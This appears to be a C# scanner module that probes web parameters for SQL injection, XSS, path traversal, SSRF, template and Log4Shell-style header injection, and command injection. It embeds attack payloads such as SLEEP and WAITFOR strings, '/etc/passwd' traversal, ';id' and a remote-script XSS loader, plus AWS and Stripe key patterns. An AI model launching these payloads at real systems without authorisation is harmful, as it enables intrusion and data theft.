using System;
using System.Collections.Concurrent;
using System.Collections.Generic;
using System.Linq;
using System.Net.Http;
using System.Text;
using System.Text.RegularExpressions;
using System.Threading;
using System.Threading.Tasks;
using desktop_csharp.Core;

namespace desktop_csharp.Services
{
    public class VulnEngine : IVulnerabilityScanner
    {
        private readonly EthicalHttpClient _httpClient;
        private readonly Action<string, string, string>? _log;
        private int _findingIdCounter;

        private static readonly string[] SqlErrorSignatures = new[]
        {
            "sql syntax", "mysql_fetch", "ora-", "microsoft ole db", "odbc",
            "sqlite_error", "pg_query", "postgresql", "syntax error",
            "unclosed quotation", "quoted string not properly terminated",
            "pg_exec", "sybase message", "invalid object name",
            "unexpected end of sql command", "pg_prepare", "warning: mysql",
            "invalid input syntax for type", "valid postgresql", "maria db"
        };

        private static readonly string[] NoSqlErrorSignatures = new[]
        {
            "mongoerror", "mongoservererror", "bsontypeerror", "casterror",
            "e11000 duplicate key", "$err", "unknown operator",
            "cannot apply $ne", "couchdb", "rethinkdb"
        };

        private const string XssCanaryTemplate = "<hkcube{0}>";

        private static readonly string[] AuthLoginPaths = new[]
        {
            "/login", "/signin", "/auth", "/admin/login", "/user/login",
            "/account/login", "/wp-login.php", "/administrator"
        };

        private static readonly Dictionary<string, string> SevColors = new()
        {
            [SeverityLevel.Critical.ToString()] = "#ff3366",
            [SeverityLevel.High.ToString()]     = "#ff9900",
            [SeverityLevel.Medium.ToString()]   = "#ffcc00",
            [SeverityLevel.Low.ToString()]      = "#00ccff",
        };

        public VulnEngine(EthicalHttpClient httpClient, Action<string, string, string>? log = null)
        {
            _httpClient = httpClient;
            _log = log;
        }

        // ── BCL-only query string helpers ────────────────────────────────────
        private static Dictionary<string, string> ParseQueryString(string query)
        {
            var result = new Dictionary<string, string>(StringComparer.OrdinalIgnoreCase);
            if (string.IsNullOrEmpty(query)) return result;
            string q = query.TrimStart('?');
            foreach (var part in q.Split('&', StringSplitOptions.RemoveEmptyEntries))
            {
                int eq = part.IndexOf('=');
                if (eq < 0)
                    result[Uri.UnescapeDataString(part)] = string.Empty;
                else
                    result[Uri.UnescapeDataString(part[..eq])] = Uri.UnescapeDataString(part[(eq + 1)..]);
            }
            return result;
        }

        private static string BuildQueryString(Dictionary<string, string> dict) =>
            string.Join("&", dict.Select(kvp =>
                Uri.EscapeDataString(kvp.Key) + "=" + Uri.EscapeDataString(kvp.Value)));

        // ── SQL Injection ─────────────────────────────────────────────────────
        public async Task<List<VulnerabilityReport>> ScanForInjectionAsync(
            ScanTarget target, List<string> urls, ScanConfiguration config, CancellationToken ct)
        {
            var findings = new ConcurrentBag<VulnerabilityReport>();
            var sem = new SemaphoreSlim(10, 10);

            var urlsWithParams = urls.Where(u => u.Contains('?')).Take(50).ToList();

            var tasks = urlsWithParams.Select(url => Task.Run(async () =>
            {
                await sem.WaitAsync(ct);
                try
                {
                    var result = await TestSqlInjectionAsync(url, target, config, ct);
                    if (result != null) findings.Add(result);
                }
                catch (OperationCanceledException) when (ct.IsCancellationRequested) { throw; }
                catch (Exception ex) { _log?.Invoke("WARNING:", $" SQLi scan error on {url}: {ex.Message}", "#ffcc00"); }
                finally { sem.Release(); }
            }, ct));

            await Task.WhenAll(tasks);
            return findings.ToList();
        }

        private async Task<VulnerabilityReport?> TestSqlInjectionAsync(string url, ScanTarget target, ScanConfiguration config, CancellationToken ct)
        {
            if (!Uri.TryCreate(url, UriKind.Absolute, out var uri)) return null;
            var queryParams = ParseQueryString(uri.Query);
            if (queryParams.Count == 0) return null;
            string baseUrl = uri.GetLeftPart(UriPartial.Path);

            var baseSw = System.Diagnostics.Stopwatch.StartNew();
            using var baseResp = await _httpClient.GetAsync(url, ct);
            baseSw.Stop();
            if (baseResp == null) return null;
            string baseBody = (await baseResp.Content.ReadAsStringAsync(ct)).ToLower();

            foreach (string paramName in queryParams.Keys)
            {
                if (string.IsNullOrEmpty(paramName)) continue;

                var errorParams = ParseQueryString(uri.Query);
                errorParams[paramName] = queryParams[paramName] + "'";
                string errorUrl = baseUrl + "?" + BuildQueryString(errorParams);
                using var errorResp = await _httpClient.GetAsync(errorUrl, ct);
                if (errorResp != null)
                {
                    string errorBody = (await errorResp.Content.ReadAsStringAsync(ct)).ToLower();
                    string errorSig = SqlErrorSignatures.FirstOrDefault(sig => errorBody.Contains(sig) && !baseBody.Contains(sig)) ?? "";
                    if (!string.IsNullOrEmpty(errorSig))
                    {
                        return MakeSqliReport(paramName, url, "error-based",
                            $"SQL error pattern '{errorSig}' found after injecting single-quote into '{paramName}'",
                            errorSig);
                    }
                }

                string origVal = queryParams.GetValueOrDefault(paramName) ?? "1";
                var trueParams  = ParseQueryString(uri.Query);
                var falseParams = ParseQueryString(uri.Query);
                trueParams[paramName]  = origVal + " AND 1=1";
                falseParams[paramName] = origVal + " AND 1=2";

                using var trueResp  = await _httpClient.GetAsync(baseUrl + "?" + BuildQueryString(trueParams), ct);
                using var falseResp = await _httpClient.GetAsync(baseUrl + "?" + BuildQueryString(falseParams), ct);

                if (trueResp != null && falseResp != null)
                {
                    string trueBody  = await trueResp.Content.ReadAsStringAsync(ct);
                    string falseBody = await falseResp.Content.ReadAsStringAsync(ct);
                    double diffTrueFalse = Math.Abs(trueBody.Length - falseBody.Length) / (double)Math.Max(trueBody.Length, 1);
                    double diffFalseBase = Math.Abs(baseBody.Length - falseBody.Length) / (double)Math.Max(baseBody.Length, 1);
                    if (diffTrueFalse > 0.15 && diffFalseBase > 0.15 && trueBody.Length > 50)
                    {
                        return MakeSqliReport(paramName, url, "boolean-blind",
                            $"Response differed by {diffTrueFalse:P0} between true/false conditions on '{paramName}'",
                            $"Base: {baseBody.Length} bytes, True: {trueBody.Length} bytes, False: {falseBody.Length} bytes");
                    }
                }

                // 3. Time-based blind
                var timePayloads = new[] { "'; WAITFOR DELAY '0:0:5'-- ", "' OR pg_sleep(5)-- ", "' OR SLEEP(5)-- " };
                long timeThreshold = Math.Max(4500, baseSw.ElapsedMilliseconds + 4000);
                foreach (var payload in timePayloads)
                {
                    var timeParams = ParseQueryString(uri.Query);
                    timeParams[paramName] = origVal + payload;
                    var sw = System.Diagnostics.Stopwatch.StartNew();
                    using var timeResp = await _httpClient.GetAsync(baseUrl + "?" + BuildQueryString(timeParams), ct);
                    sw.Stop();
                    if (timeResp != null && sw.ElapsedMilliseconds > timeThreshold)
                    {
                        var report = MakeSqliReport(paramName, url, "time-based-blind",
                            $"Server delayed response by {sw.ElapsedMilliseconds}ms for payload: {payload}",
                            $"Payload injected: {payload}");

                        // If Deep Scan is enabled, perform heavy blind SQLi check (database length/initial char)
                        if (config.DeepScan)
                        {
                            var deepSw = System.Diagnostics.Stopwatch.StartNew();
                            var deepParams = ParseQueryString(uri.Query);
                            deepParams[paramName] = origVal + "' OR IF(LENGTH(DATABASE())>0,SLEEP(3),0)-- ";
                            using var deepResp = await _httpClient.GetAsync(baseUrl + "?" + BuildQueryString(deepParams), ct);
                            deepSw.Stop();

                            if (deepResp != null && deepSw.ElapsedMilliseconds > Math.Max(2500, baseSw.ElapsedMilliseconds + 2200))
                            {
                                report.Title += " [Deep Scan Verified]";
                                report.Description += "\nDeep Scan verified data extraction capabilities: successfully proved DATABASE() length > 0 using time-based IF inference.";
                            }
                        }
                        return report;
                    }
                }
            }
            return null;
        }

        private VulnerabilityReport MakeSqliReport(string param, string url, string technique, string desc, string evidence)
            => new VulnerabilityReport
            {
                Id = Interlocked.Increment(ref _findingIdCounter),
                Severity = SeverityLevel.Critical, Category = VulnCategory.SqlInjection,
                Title = $"SQL Injection ({technique}) in '{param}' Parameter",
                Description = desc, AffectedPath = url, HttpMethod = "GET",
                VulnerableParameter = param, Evidence = evidence,
                Remediation = "Use parameterized queries / prepared statements. Never concatenate user input into SQL.",
                CvssScore = 9.8, CweId = "CWE-89", Confidence = 0.9
            };

        // ── XSS ───────────────────────────────────────────────────────────────
        public async Task<List<VulnerabilityReport>> ScanForXssAsync(
            ScanTarget target, List<string> urls, ScanConfiguration config, CancellationToken ct)
        {
            var findings = new ConcurrentBag<VulnerabilityReport>();
            var sem = new SemaphoreSlim(10, 10);
            var urlsWithParams = urls.Where(u => u.Contains('?')).Take(50).ToList();

            var tasks = urlsWithParams.Select(url => Task.Run(async () =>
            {
                await sem.WaitAsync(ct);
                try
                {
                    var result = await TestXssAsync(url, target, ct);
                    if (result != null) findings.Add(result);
                }
                catch (OperationCanceledException) when (ct.IsCancellationRequested) { throw; }
                catch (Exception ex) { _log?.Invoke("WARNING:", $" XSS scan error on {url}: {ex.Message}", "#ffcc00"); }
                finally { sem.Release(); }
            }, ct));

            await Task.WhenAll(tasks);
            return findings.ToList();
        }

        private async Task<VulnerabilityReport?> TestXssAsync(string url, ScanTarget target, CancellationToken ct)
        {
            if (!Uri.TryCreate(url, UriKind.Absolute, out var uri)) return null;
            var queryParams = ParseQueryString(uri.Query);
            if (queryParams.Count == 0) return null;
            string baseUrl = uri.GetLeftPart(UriPartial.Path);
            string canaryId = Random.Shared.Next(10000, 99999).ToString();
            string canary = string.Format(XssCanaryTemplate, canaryId);

            foreach (string paramName in queryParams.Keys)
            {
                if (string.IsNullOrEmpty(paramName)) continue;
                var testParams = ParseQueryString(uri.Query);
                testParams[paramName] = canary;
                string testUrl = baseUrl + "?" + BuildQueryString(testParams);

                using var resp = await _httpClient.GetAsync(testUrl, ct);
                if (resp == null) continue;
                string mediaType = resp.Content.Headers.ContentType?.MediaType ?? "text/html";
                if (!mediaType.Contains("html", StringComparison.OrdinalIgnoreCase) &&
                    !mediaType.Contains("xml", StringComparison.OrdinalIgnoreCase))
                    continue;
                string body = await resp.Content.ReadAsStringAsync(ct);

                if (body.Contains(canary))
                {
                    string encoded = canary.Replace("<", "&lt;").Replace(">", "&gt;");
                    if (!body.Contains(encoded) || body.IndexOf(canary) < body.IndexOf(encoded))
                    {
                        return new VulnerabilityReport
                        {
                            Id = Interlocked.Increment(ref _findingIdCounter),
                            Severity = SeverityLevel.High, Category = VulnCategory.CrossSiteScripting,
                            Title = $"Reflected XSS in '{paramName}' Parameter",
                            Description = $"Parameter '{paramName}' reflects input without HTML encoding.",
                            AffectedPath = url, HttpMethod = "GET", VulnerableParameter = paramName,
                            Evidence = $"Canary '{canary}' found unescaped in response.",
                            Remediation = "HTML-encode all user input before rendering. Add Content-Security-Policy header.",
                            CvssScore = 7.5, CweId = "CWE-79", Confidence = 0.95
                        };
                    }
                }
            }
            return null;
        }

        // ── Broken Auth ───────────────────────────────────────────────────────
        public async Task<List<VulnerabilityReport>> ScanForBrokenAuthAsync(
            ScanTarget target, List<string> urls, ScanConfiguration config, CancellationToken ct)
        {
            var findings = new List<VulnerabilityReport>();
            var baseUri = new Uri(target.BaseUrl);

            foreach (string path in AuthLoginPaths)
            {
                ct.ThrowIfCancellationRequested();
                try
                {
                    string loginUrl = new Uri(baseUri, path).ToString();
                    if (!target.IsInScope(loginUrl)) continue;

                    var resp = await _httpClient.GetAsync(loginUrl, ct);
                    if (resp == null) continue;

                    if ((int)resp.StatusCode == 200)
                    {
                        var body = (await resp.Content.ReadAsStringAsync(ct)).ToLower();
                        if (body.Contains("password") && (body.Contains("username") || body.Contains("email")))
                        {
                            findings.Add(new VulnerabilityReport
                            {
                                Id = Interlocked.Increment(ref _findingIdCounter),
                                Severity = SeverityLevel.Medium, Category = VulnCategory.BrokenAuthentication,
                                Title = $"Login Form Discovered: {path}",
                                Description = $"Login form found at {loginUrl}. Verify rate limiting, lockout, and MFA are implemented.",
                                AffectedPath = loginUrl, HttpMethod = "GET",
                                Evidence = "HTTP 200 with password and username/email fields detected.",
                                Remediation = "Implement account lockout after 5 failed attempts, MFA, and secure password reset.",
                                CvssScore = 5.3, CweId = "CWE-307", Confidence = 0.85
                            });
                        }
                    }
                }
                catch (OperationCanceledException) when (ct.IsCancellationRequested) { throw; }
                catch (Exception ex) { _log?.Invoke("WARNING:", $" Auth scan error: {ex.Message}", "#ffcc00"); }
            }
            return findings;
        }

        // ── Security Misconfigurations ────────────────────────────────────────
        public async Task<List<VulnerabilityReport>> ScanForMisconfigAsync(
            ScanTarget target, List<string> urls, ScanConfiguration config, CancellationToken ct)
        {
            var findings = new ConcurrentBag<VulnerabilityReport>();
            var baseUri = new Uri(target.BaseUrl);
            var allTasks = new List<Task>();
            var sem = new SemaphoreSlim(10, 10);

            // Check for error page info disclosure
            var errorPaths = new[] { "/thispagedoesnotexist12345", "/?id='", "/admin", "/phpinfo.php" };
            foreach (string path in errorPaths)
            {
                string checkUrl;
                try { checkUrl = new Uri(baseUri, path).ToString(); }
                catch { continue; }
                if (!target.IsInScope(checkUrl)) continue;

                allTasks.Add(Task.Run(async () =>
                {
                    await sem.WaitAsync(ct);
                    try
                    {
                        var resp = await _httpClient.GetAsync(checkUrl, ct);
                        if (resp == null) return;
                        var body = (await resp.Content.ReadAsStringAsync(ct)).ToLower();

                        if ((int)resp.StatusCode == 200 && path == "/phpinfo.php")
                        {
                            findings.Add(new VulnerabilityReport
                            {
                                Id = Interlocked.Increment(ref _findingIdCounter),
                                Severity = SeverityLevel.High, Category = VulnCategory.SecurityMisconfiguration,
                                Title = "PHP Info Page Exposed",
                                Description = "phpinfo() exposes server configuration, PHP version, and environment variables.",
                                AffectedPath = checkUrl, Evidence = "HTTP 200 response from /phpinfo.php",
                                Remediation = "Remove phpinfo.php from production servers.",
                                CvssScore = 7.5, CweId = "CWE-200", Confidence = 1.0
                            });
                        }

                        if (body.Contains("stack trace") || body.Contains("exception in") || body.Contains("at system."))
                        {
                            findings.Add(new VulnerabilityReport
                            {
                                Id = Interlocked.Increment(ref _findingIdCounter),
                                Severity = SeverityLevel.Medium, Category = VulnCategory.SecurityMisconfiguration,
                                Title = "Stack Trace Disclosure in Error Response",
                                Description = "Server reveals internal stack traces in error responses, exposing code structure.",
                                AffectedPath = checkUrl, Evidence = "Stack trace keywords found in response body.",
                                Remediation = "Disable detailed error pages in production. Use custom error pages.",
                                CvssScore = 5.3, CweId = "CWE-209", Confidence = 0.85
                            });
                        }
                    }
                    catch (OperationCanceledException) when (ct.IsCancellationRequested) { throw; }
                    catch (Exception ex) { _log?.Invoke("WARNING:", $" Misconfig scan error on {checkUrl}: {ex.Message}", "#ffcc00"); }
                    finally { sem.Release(); }
                }, ct));
            }

            await Task.WhenAll(allTasks);
            return findings.ToList();
        }

        // ── Phase 1: LFI & Path Traversal ─────────────────────────────────────
        public async Task<List<VulnerabilityReport>> ScanForLfiAsync(ScanTarget target, List<string> urls, ScanConfiguration config, CancellationToken ct)
        {
            var findings = new ConcurrentBag<VulnerabilityReport>();
            var urlsWithParams = urls.Where(u => u.Contains('?')).Take(30).ToList();
            var lfiPayloads = new[] { "../../../../etc/passwd", "..\\..\\..\\..\\windows\\win.ini", "/etc/passwd", "file:///etc/passwd" };
            
            var sem = new SemaphoreSlim(10, 10);
            var tasks = urlsWithParams.Select(url => Task.Run(async () =>
            {
                await sem.WaitAsync(ct);
                try
                {
                    if (!Uri.TryCreate(url, UriKind.Absolute, out var uri)) return;
                    var queryParams = ParseQueryString(uri.Query);
                    string baseUrl = uri.GetLeftPart(UriPartial.Path);
                    using var baseLfiResp = await _httpClient.GetAsync(url, ct);
                    string baseLfiBody = baseLfiResp != null ? (await baseLfiResp.Content.ReadAsStringAsync(ct)).ToLower() : "";

                    foreach (string paramName in queryParams.Keys)
                    {
                        foreach (var payload in lfiPayloads)
                        {
                            var testParams = ParseQueryString(uri.Query);
                            testParams[paramName] = payload;
                            string testUrl = baseUrl + "?" + BuildQueryString(testParams);
                            using var resp = await _httpClient.GetAsync(testUrl, ct);
                            if (resp == null) continue;
                            string body = (await resp.Content.ReadAsStringAsync(ct)).ToLower();
                            string[] sigs = { "root:x:0:0:", "[extensions]", "mpextfilter" };
                            string? matchedSig = sigs.FirstOrDefault(s => body.Contains(s) && !baseLfiBody.Contains(s));
                            if (matchedSig != null)
                            {
                                findings.Add(new VulnerabilityReport
                                {
                                    Id = Interlocked.Increment(ref _findingIdCounter),
                                    Severity = SeverityLevel.Critical, Category = VulnCategory.LocalFileInclusion,
                                    Title = $"Path Traversal / LFI in '{paramName}'",
                                    Description = $"Successfully read local file via {payload}.",
                                    AffectedPath = url, HttpMethod = "GET", VulnerableParameter = paramName,
                                    Evidence = $"Signature '{matchedSig}' observed for payload: {payload}",
                                    Remediation = "Validate input strictly. Do not pass user input to file system APIs.",
                                    CvssScore = 9.8, CweId = "CWE-22", Confidence = 0.95
                                });
                                break;
                            }
                        }
                    }
                }
                catch (OperationCanceledException) when (ct.IsCancellationRequested) { throw; }
                catch (Exception ex) { _log?.Invoke("WARNING:", $" LFI scan error on {url}: {ex.Message}", "#ffcc00"); }
                finally { sem.Release(); }
            }, ct));
            await Task.WhenAll(tasks);
            return findings.ToList();
        }

        // ── Phase 1: Passive Secrets & CSRF ───────────────────────────────────
        public async Task<List<VulnerabilityReport>> ScanForSecretsAndCsrfAsync(ScanTarget target, List<string> urls, ScanConfiguration config, CancellationToken ct)
        {
            var findings = new ConcurrentBag<VulnerabilityReport>();
            var sem = new SemaphoreSlim(10, 10);
            var sampleUrls = urls.Take(50).ToList(); // Check first 50 unique URLs
            
            var awsRegex = new Regex(@"(A3T[A-Z0-9]|AKIA|AGPA|AIDA|AROA|AIPA|ANPA|ANVA|ASIA)[A-Z0-9]{16}");
            var stripeRegex = new Regex(@"sk_live_[0-9a-zA-Z]{24}");

            var tasks = sampleUrls.Select(url => Task.Run(async () =>
            {
                await sem.WaitAsync(ct);
                try
                {
                    var resp = await _httpClient.GetAsync(url, ct);
                    if (resp == null) return;
                    string body = await resp.Content.ReadAsStringAsync(ct);
                    
                    if (awsRegex.IsMatch(body) || stripeRegex.IsMatch(body))
                    {
                        findings.Add(new VulnerabilityReport
                        {
                            Id = Interlocked.Increment(ref _findingIdCounter), Severity = SeverityLevel.High,
                            Category = VulnCategory.InformationDisclosure, Title = "Exposed Secret/API Key Detected",
                            Description = "Found AWS or Stripe key in the response body.", AffectedPath = url,
                            Remediation = "Remove hardcoded secrets from client-side code and rotate keys immediately.",
                            CvssScore = 7.5, CweId = "CWE-798", Confidence = 0.9
                        });
                    }

                    if (body.Contains("<form", StringComparison.OrdinalIgnoreCase) && 
                        !body.Contains("csrf", StringComparison.OrdinalIgnoreCase) && 
                        !body.Contains("_token", StringComparison.OrdinalIgnoreCase))
                    {
                        findings.Add(new VulnerabilityReport
                        {
                            Id = Interlocked.Increment(ref _findingIdCounter), Severity = SeverityLevel.Medium,
                            Category = VulnCategory.CrossSiteRequestForgery, Title = "Form without Anti-CSRF Token",
                            Description = "HTML form does not contain any hidden CSRF token fields.", AffectedPath = url,
                            Remediation = "Implement Anti-CSRF tokens for all state-changing requests.",
                            CvssScore = 5.4, CweId = "CWE-352", Confidence = 0.7
                        });
                    }
                }
                catch (OperationCanceledException) when (ct.IsCancellationRequested) { throw; }
                catch (Exception ex) { _log?.Invoke("WARNING:", $" CSRF/Secrets scan error on {url}: {ex.Message}", "#ffcc00"); }
                finally { sem.Release(); }
            }, ct));
            await Task.WhenAll(tasks);
            return findings.ToList();
        }

        // ── Phase 2: OAST / SSRF Injection ────────────────────────────────────
        public async Task<List<VulnerabilityReport>> ScanForSsrfAsync(ScanTarget target, List<string> urls, string oastUrl, ScanConfiguration config, CancellationToken ct)
        {
            var findings = new ConcurrentBag<VulnerabilityReport>();
            if (!config.OastEnabled || string.IsNullOrEmpty(oastUrl)) return findings.ToList();

            var urlsWithParams = urls.Where(u => u.Contains('?')).Take(50).ToList();
            var sem = new SemaphoreSlim(10, 10);
            
            var normalizedOast = oastUrl.StartsWith("http", StringComparison.OrdinalIgnoreCase) ? oastUrl : $"http://{oastUrl}";
            var payloads = new[] { normalizedOast, $"{normalizedOast.TrimEnd('/')}/test" }.Distinct().ToArray();

            var tasks = urlsWithParams.Select(url => Task.Run(async () =>
            {
                await sem.WaitAsync(ct);
                try
                {
                    if (!Uri.TryCreate(url, UriKind.Absolute, out var uri)) return;
                    var queryParams = ParseQueryString(uri.Query);
                    string baseUrl = uri.GetLeftPart(UriPartial.Path);

                    foreach (string paramName in queryParams.Keys)
                    {
                        foreach (var payload in payloads)
                        {
                            var testParams = ParseQueryString(uri.Query);
                            testParams[paramName] = payload;
                            string testUrl = baseUrl + "?" + BuildQueryString(testParams);
                            
                            // We don't care about the response. OAST server will catch the callback asynchronously.
                            _ = await _httpClient.GetAsync(testUrl, ct);
                        }
                    }
                }
                catch (OperationCanceledException) when (ct.IsCancellationRequested) { throw; }
                catch (Exception ex) { _log?.Invoke("WARNING:", $" SSRF scan error on {url}: {ex.Message}", "#ffcc00"); }
                finally { sem.Release(); }
            }, ct));

            await Task.WhenAll(tasks);
            return findings.ToList(); // Always empty here; actual SSRF is caught in Orchestrator Phase 4.
        }

        // ── Phase 2: Deep Parameter Fuzzing ───────────────────────────────────
        public async Task<List<VulnerabilityReport>> ScanForDeepFuzzAsync(ScanTarget target, List<string> urls, ScanConfiguration config, CancellationToken ct)
        {
            var findings = new ConcurrentBag<VulnerabilityReport>();
            if (!config.DeepScan) return findings.ToList();

            var urlsWithParams = urls.Where(u => u.Contains('?')).Take(50).ToList();
            var sem = new SemaphoreSlim(10, 10);
            
            var fuzzPayloads = new[] { "%00", "'", "\"", "<", ">", ";", "|", "&", "$", "${7*7}", "{{7*7}}" };
            var domXssPayloads = new[] { 
                "#\"><img src=x onerror=alert(1)>", 
                "javascript:alert(1)//", 
                "javascript:eval('var a=document.createElement(\\'script\\');a.src=\\'http://xss.rocks/xss.js\\';document.body.appendChild(a)')" 
            };
            var jsSinks = new[] { "eval(", "innerHTML", "document.write(", "setTimeout(", "window.location" };

            var tasks = urlsWithParams.Select(url => Task.Run(async () =>
            {
                await sem.WaitAsync(ct);
                try
                {
                    if (!Uri.TryCreate(url, UriKind.Absolute, out var uri)) return;
                    var queryParams = ParseQueryString(uri.Query);
                    string baseUrl = uri.GetLeftPart(UriPartial.Path);

                    using var baseFuzzResp = await _httpClient.GetAsync(url, ct);
                    string baseFuzzBody = baseFuzzResp != null ? await baseFuzzResp.Content.ReadAsStringAsync(ct) : "";

                    foreach (string paramName in queryParams.Keys)
                    {
                        // 1. Standard Error/Crash Fuzzing
                        foreach (var payload in fuzzPayloads)
                        {
                            var testParams = ParseQueryString(uri.Query);
                            testParams[paramName] = queryParams[paramName] + payload;
                            string testUrl = baseUrl + "?" + BuildQueryString(testParams);
                            
                            using var resp = await _httpClient.GetAsync(testUrl, ct);
                            if (resp == null) continue;

                            string fuzzBody = await resp.Content.ReadAsStringAsync(ct);

                            if ((int)resp.StatusCode == 500)
                            {
                                findings.Add(new VulnerabilityReport
                                {
                                    Id = Interlocked.Increment(ref _findingIdCounter), Severity = SeverityLevel.Medium,
                                    Category = VulnCategory.SecurityMisconfiguration, Title = $"Server Error (500) via Fuzzing '{paramName}'",
                                    Description = $"Injecting '{payload}' into parameter '{paramName}' caused an Internal Server Error. This may indicate unhandled exceptions or potential injection vectors.",
                                    AffectedPath = url, HttpMethod = "GET", VulnerableParameter = paramName,
                                    Evidence = $"Payload: {payload} -> HTTP 500",
                                    Remediation = "Implement proper error handling and input validation.",
                                    CvssScore = 5.0, CweId = "CWE-20", Confidence = 0.8
                                });
                                break; 
                            }

                            // SSTI Detection: check if template expression was evaluated cleanly without baseline false positive
                            if ((payload.Contains("{{7*7}}") || payload.Contains("${7*7}"))
                                && fuzzBody.Contains("49")
                                && !baseFuzzBody.Contains("49")
                                && !fuzzBody.Contains(payload))
                            {
                                findings.Add(new VulnerabilityReport
                                {
                                    Id = Interlocked.Increment(ref _findingIdCounter), Severity = SeverityLevel.Critical,
                                    Category = VulnCategory.Unknown, Title = $"Server-Side Template Injection (SSTI) in '{paramName}'",
                                    Description = $"Injecting '{payload}' into parameter '{paramName}' caused the server to evaluate the expression and return '49', indicating server-side template injection.",
                                    AffectedPath = url, HttpMethod = "GET", VulnerableParameter = paramName,
                                    Evidence = $"Payload: {payload} → Response contains '49'",
                                    Remediation = "Never pass user input directly to template engines. Use sandboxed rendering.",
                                    CvssScore = 9.8, CweId = "CWE-1336", Confidence = 0.95
                                });
                                break;
                            }
                        }

                        // 2. DOM-Based XSS Sink Fuzzing
                        foreach (var payload in domXssPayloads)
                        {
                            var testParams = ParseQueryString(uri.Query);
                            testParams[paramName] = queryParams[paramName] + payload;
                            string testUrl = baseUrl + "?" + BuildQueryString(testParams);
                            
                            var resp = await _httpClient.GetAsync(testUrl, ct);
                            if (resp == null) continue;
                            
                            string body = await resp.Content.ReadAsStringAsync(ct);
                            
                            if (body.Contains(payload))
                            {
                                // Payload reflected, now check if it's near a dangerous JS sink
                                bool sinkFound = false;
                                foreach(var sink in jsSinks)
                                {
                                    if(body.Contains(sink)) { sinkFound = true; break; }
                                }
                                
                                if(sinkFound)
                                {
                                    findings.Add(new VulnerabilityReport
                                    {
                                        Id = Interlocked.Increment(ref _findingIdCounter), Severity = SeverityLevel.High,
                                        Category = VulnCategory.CrossSiteScripting, Title = $"DOM-Based XSS via '{paramName}'",
                                        Description = $"The payload '{payload}' injected into parameter '{paramName}' was reflected in the response body alongside a dangerous JavaScript sink (e.g. eval, innerHTML).",
                                        AffectedPath = url, HttpMethod = "GET", VulnerableParameter = paramName,
                                        Evidence = $"Reflected Payload: {payload}\nDangerous Sinks detected nearby.",
                                        Remediation = "Contextually encode user input before rendering it in the DOM. Avoid using dangerous sinks like innerHTML.",
                                        CvssScore = 7.5, CweId = "CWE-79", Confidence = 0.85
                                    });
                                    break; 
                                }
                            }
                        }
                    }
                }
                catch (OperationCanceledException) when (ct.IsCancellationRequested) { throw; }
                catch (Exception ex) { _log?.Invoke("WARNING:", $" Deep fuzz error on {url}: {ex.Message}", "#ffcc00"); }
                finally { sem.Release(); }
            }, ct));

            await Task.WhenAll(tasks);
            return findings.ToList();
        }
        public async Task<List<VulnerabilityReport>> ScanForHeaderInjectionAsync(ScanTarget target, string oastUrl, ScanConfiguration config, CancellationToken ct)
        {
            var findings = new ConcurrentBag<VulnerabilityReport>();
            if (!config.DeepScan) return findings.ToList();

            string oastAuthority = "localhost";
            if (!string.IsNullOrEmpty(oastUrl) && Uri.TryCreate(oastUrl, UriKind.Absolute, out var oastUri))
                oastAuthority = oastUri.Authority;
            else if (!string.IsNullOrEmpty(oastUrl))
                oastAuthority = oastUrl;

            string httpOast = oastUrl.StartsWith("http", StringComparison.OrdinalIgnoreCase)
                ? oastUrl
                : $"http://{oastAuthority}";

            var payloads = new[] 
            {
                "${jndi:ldap://127.0.0.1/a}",
                $"${{jndi:ldap://{oastAuthority}/a}}",
                httpOast
            }.Where(p => !string.IsNullOrEmpty(p)).Distinct().ToList();

            if (payloads.Count == 0) return findings.ToList();

            var headersToInject = new[] { "User-Agent", "X-Forwarded-For", "Referer", "X-Api-Version", "Contact" };
            
            try
            {
                var testUrl = target.BaseUrl;

                foreach (var header in headersToInject)
                {
                    foreach (var payload in payloads)
                    {
                        using var req = new HttpRequestMessage(HttpMethod.Get, testUrl);
                        req.Headers.TryAddWithoutValidation(header, payload);
                        
                        try 
                        {
                            using var _ = await _httpClient.SendRawAsync(req, ct);
                        }
                        catch (OperationCanceledException) when (ct.IsCancellationRequested) { throw; }
                        catch { /* Ignore connection errors during fuzzing */ }
                    }
                }
            }
            catch (OperationCanceledException) when (ct.IsCancellationRequested) { throw; }
            catch (Exception ex) { _log?.Invoke("WARNING:", $" Header fuzzing error: {ex.Message}", "#ffcc00"); }
            
            // SSRF / Log4Shell will be caught out-of-band by the OastService asynchronously.
            return findings.ToList();
        }
        // ── Command Injection (RCE) ──────────────────────────────────────────
        public async Task<List<VulnerabilityReport>> ScanForCommandInjectionAsync(ScanTarget target, List<string> urls, ScanConfiguration config, CancellationToken ct)
        {
            var findings = new ConcurrentBag<VulnerabilityReport>();
            var sem = new SemaphoreSlim(10, 10);
            var urlsWithParams = urls.Where(u => u.Contains('?')).Take(20).ToList();

            var payloads = new[] { ";id", "|whoami", "`cat /etc/passwd`", "& echo vulnerable" };

            var tasks = urlsWithParams.Select(url => Task.Run(async () =>
            {
                await sem.WaitAsync(ct);
                try
                {
                    if (!Uri.TryCreate(url, UriKind.Absolute, out var uri)) return;
                    var queryParams = ParseQueryString(uri.Query);

                    using var baseCmdResp = await _httpClient.GetAsync(url, ct);
                    string baseCmdBody = baseCmdResp != null ? await baseCmdResp.Content.ReadAsStringAsync(ct) : "";
                    
                    foreach (var p in queryParams.Keys.ToList())
                    {
                        foreach (var payload in payloads)
                        {
                            var testParams = new Dictionary<string, string>(queryParams, StringComparer.OrdinalIgnoreCase);
                            testParams[p] = (queryParams.GetValueOrDefault(p) ?? "") + payload;
                            var testUrl = $"{uri.GetLeftPart(UriPartial.Path)}?{BuildQueryString(testParams)}";
                            
                            using var response = await _httpClient.GetAsync(testUrl, ct);
                            if (response == null) continue;
                            
                            var body = await response.Content.ReadAsStringAsync(ct);
                            bool shellOutput = ((body.Contains("uid=") && body.Contains("gid=")) && !baseCmdBody.Contains("uid="))
                                            || (body.Contains("root:x:0:0") && !baseCmdBody.Contains("root:x:0:0"))
                                            || (payload.Contains("echo vulnerable") && body.Contains("vulnerable") && !baseCmdBody.Contains("vulnerable"));
                            if (shellOutput)
                            {
                                findings.Add(new VulnerabilityReport
                                {
                                    Id = Interlocked.Increment(ref _findingIdCounter), Severity = SeverityLevel.Critical,
                                    Category = VulnCategory.Unknown, Title = "Command Injection (RCE)",
                                    Description = $"Parameter '{p}' executes OS shell commands when supplied metacharacter payload '{payload}'.",
                                    AffectedPath = url, HttpMethod = "GET", VulnerableParameter = p,
                                    Evidence = $"Payload '{payload}' executed.", Remediation = "Use parameterized execution or avoid shell invocation entirely.",
